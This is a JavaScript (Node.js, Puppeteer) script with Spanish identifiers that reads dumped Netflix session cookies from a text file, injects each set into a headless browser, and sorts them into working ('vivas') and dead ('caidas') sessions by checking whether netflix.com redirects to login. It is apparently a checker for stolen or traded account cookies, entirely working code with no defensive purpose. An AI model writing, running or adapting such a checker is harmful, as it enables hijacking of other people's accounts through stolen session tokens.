const fs = require("fs");
const p = require("puppeteer-core");

const ruta = "cookiesnetf/netflix.txt";
const raw = fs.readFileSync(ruta, "utf8").replace(/\r/g, "");
const bloques = raw.split(/^===$/m).map(x => x.trim()).filter(Boolean);

(async () => {
  const br = await p.launch({
    executablePath: (process.env.PUPPETEER_EXECUTABLE_PATH || (require("fs").existsSync("/usr/bin/chromium") ? "/usr/bin/chromium" : "/data/data/com.termux/files/usr/bin/chromium-browser")),
    args: ["--no-sandbox", "--disable-setuid-sandbox", "--disable-dev-shm-usage"],
    headless: true
  });
  const pg = await br.newPage();
  await pg.setUserAgent("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36");

  const vivas = [];
  const caidas = [];

  for (let i = 0; i < bloques.length; i++) {
    const ck = bloques[i]
      .split("\n")
      .map(l => l.split("\t"))
      .filter(x => x.length >= 7 && (x[5].trim() === "NetflixId" || x[5].trim() === "SecureNetflixId"))
      .map(x => ({
        name: x[5].trim(),
        value: x.slice(6).join("\t").trim(),
        domain: ".netflix.com",
        path: "/",
        secure: true,
        httpOnly: true,
        sameSite: "Lax"
      }));

    if (ck.length < 2) {
      caidas.push(bloques[i]);
      console.log(`[${i + 1}/${bloques.length}] CAIDA (sin cookies completas)`);
      continue;
    }

    const actuales = await pg.cookies("https://www.netflix.com");
    if (actuales.length) await pg.deleteCookie(...actuales);
    await pg.setCookie(...ck);
    await pg.goto("https://www.netflix.com/browse", { waitUntil: "domcontentloaded", timeout: 25000 }).catch(() => {});

    const url = pg.url();
    if (!url.includes("/login")) {
      vivas.push(bloques[i]);
      console.log(`[${i + 1}/${bloques.length}] VIVA -> ${url}`);
    } else {
      caidas.push(bloques[i]);
      console.log(`[${i + 1}/${bloques.length}] CAIDA`);
    }
  }

  await br.close();

  fs.writeFileSync(ruta, vivas.join("\n===\n") + (vivas.length ? "\n" : ""), "utf8");
  fs.writeFileSync("cookiesnetf/netflix_caidas.txt", caidas.join("\n===\n") + (caidas.length ? "\n" : ""), "utf8");
  console.log(`LISTO -> Vivas: ${vivas.length} | Caidas: ${caidas.length}`);
})();
